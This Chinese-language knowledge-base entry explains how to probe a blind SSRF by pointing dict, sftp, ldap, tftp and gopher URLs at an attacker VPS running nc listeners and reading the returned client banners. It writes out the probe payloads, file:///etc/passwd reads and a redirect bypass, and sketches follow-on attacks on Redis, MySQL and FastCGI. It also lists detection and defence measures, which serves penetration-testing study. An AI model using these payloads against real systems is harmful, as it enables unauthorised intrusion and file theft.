---
id: web-generic-ssrf-blind-scheme-probe-oob-nc-banner
title: 无回显 SSRF 协议面枚举：VPS nc 监听 dict/sftp/ldap/tftp/gopher 回连 banner，判定支持的 scheme 与出网能力
type: scenario
domain: web
path: web/generic/ssrf
technique: blind-ssrf-scheme-probe-oob-banner
tags:
- ssrf
- blind
- oob
- scheme
- dict
- sftp
- ldap
- tftp
- gopher
- nc
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:52:21+08:00'
  notes: 已对照原文核对：dict/sftp/ldap/tftp/gopher 指向 VPS nc 监听、按 CLIENT libcurl 7.40.0 / SSH-2.0-libssh2_1.4.2 / TFTP UDP 包 / gopher 原始字节判定 scheme 与出网能力，均与原文一致；file:// 读本地文件与 http 回连为原文同节内容；未实际复现回连。
url: /docs/web/generic/ssrf/web-generic-ssrf-blind-scheme-probe-oob-nc-banner/
draft: false
kb_aliases:
- 盲 SSRF 协议探测
- dict/sftp/ldap/tftp/gopher 回连
- nc 监听 SSRF
- scheme 能力枚举
- libcurl banner 识别
---

## 一句话结论

无回显 SSRF 下，把 `url` 依次指向攻击者 VPS 上 `nc` 监听的各 scheme（`dict://`、`sftp://`、`ldap://`、`tftp://`、`gopher://` 等），观察是否收到连接及 banner（`CLIENT libcurl/7.40.0`、`SSH-2.0-libssh2_1.4.2`、TFTP 包、gopher 原始字节），即可枚举目标 SSRF 客户端支持的协议与出网能力；`file://` 用于读本地文件，http/https 用回连确认。

## 原理

- **盲 SSRF 的观测面**：服务端发起请求但不回显响应时，攻击者能控制的只有 URL 和外部监听端；让 URL 指向自己的 VPS，连接/数据包到达即证明“scheme 被支持且目标能出网”。
- **不同 scheme 的客户端指纹**：底层客户端（libcurl、libssh2、OpenLDAP 等）会按协议发送可识别的首包/banner：
  - `dict://`：发送 `CLIENT libcurl/<version>`；
  - `sftp://`：发送 `SSH-2.0-libssh2_<version>`；
  - `ldap://`/`ldaps://`/`ldapi://`：发送 LDAP 协议数据（如 `stats`/`quit`）；
  - `tftp://`：发送 UDP 数据包（block size/timeout 等）；
  - `gopher://`：发送 URL 中 `_` 后的原始字节；
  - `file://`：本地文件读取，不产生外部连接；
  - `http://`/`https://`：发送 HTTP 请求（含 UA）。
- **banner 的价值**：识别客户端库与版本，决定后续用 gopher/dict 构造原始报文（Redis/MySQL/FastCGI 等）还是只能用 HTTP；也证明目标出网路径（TCP/UDP/DNS）可用。
- **为什么成立**：SSRF 客户端按 URL scheme 分发到对应 handler；scheme 未禁用且出网未被防火墙阻断时，协议首包必然到达攻击者监听端；不同 handler 的首包不同，天然形成指纹。

## 触发条件

- 存在 SSRF 入口，URL 参数完全或部分可控，且响应不回显（或只回显状态码/布尔）。
- 攻击者 VPS 可被目标访问（出站 TCP/UDP 未限制到该地址），能在对应端口监听。
- 目标客户端未把协议限制为仅 http/https（或可绕过，如 302 跳转）。
- 需要 UDP 监听（tftp）时目标允许出站 UDP。

## 利用步骤

1. 在 VPS 上开监听：`nc -lvp 1337`（TCP）、`nc -lvup 1337`（UDP）。
2. 依次提交 `url=dict://VPS:1337/`、`url=sftp://VPS:1337/`、`url=ldap://VPS:1337/%0astats%0aquit`、`url=tftp://VPS:1337/TESTUDPPACKET`、`url=gopher://VPS:1337/_Hi%0Assrf%0Atest`。
3. 记录哪些 scheme 收到连接及首包：`CLIENT libcurl/...` 证明 dict 可用；`SSH-2.0-libssh2_...` 证明 sftp 可用；UDP 包证明 tftp；原始字节证明 gopher。
4. `file:///etc/passwd` 或 `file:///C:/Windows/win.ini` 验证本地文件读取（需有回显或二次利用点）。
5. 若 http-only，用攻击者 302 跳转到目标 scheme 绕过协议限制；若完全无回显且无出网，改用 dnslog 观察 DNS 查询。
6. 根据支持的 scheme 选择后续利用：gopher 打 Redis/MySQL/FastCGI，dict 打 Redis 单命令，http 打内网管理口。

## PoC

```bash
# VPS 监听
nc -lvp 1337

# 目标 SSRF
# url=dict://VPS:1337/
# 观察: CLIENT libcurl 7.40.0

# url=sftp://VPS:1337/
# 观察: SSH-2.0-libssh2_1.4.2
```

```bash
# UDP 监听
nc -lvup 1337
# url=tftp://VPS:1337/TESTUDPPACKET
# 观察: TESTUDPPACKET... (TFTP 包)
```

## 变体与关联

- 变体：gopher 发送任意原始字节；ldap 的 `stats`/`quit` 命令；http/https 用 UA 与 Host 识别；用 dnslog 只观测 DNS 出网。
- 关联：[[web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery]]（盲 SSRF canary 与状态码/长度/时间侧信道，用于内网主机发现）；[[web-generic-ssrf-scheme-filter-case-and-delimiter-variant-bypass]]（scheme 黑名单绕过）；[[web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol]]（dict 探测端口后 gopher 打 MySQL）；[[web-generic-ssrf-blind-logo-grabber-302-gopher-redis-reverse-shell]]（302 跳转 gopher 打 Redis）。
- 边界：目标只允许 http/https 且无法跳转时只能打 HTTP；出站被防火墙限制到攻击者地址时收不到连接；禁用 UDP 时 tftp 不可用。

## 检测与防御

- 检测：SSRF 入口出现 `dict://`、`sftp://`、`ldap://`、`tftp://`、`gopher://` 等非 http scheme；目标主机异常出站连接/UDP 包；DNS 日志中的可疑域名。
- 防御：仅允许 http/https 并做协议白名单；出站防火墙限制目标与端口；禁用不需要的 URL scheme；统一错误信息、限制返回内容；对 SSRF 入口做目标地址解析与内网 IP 校验。
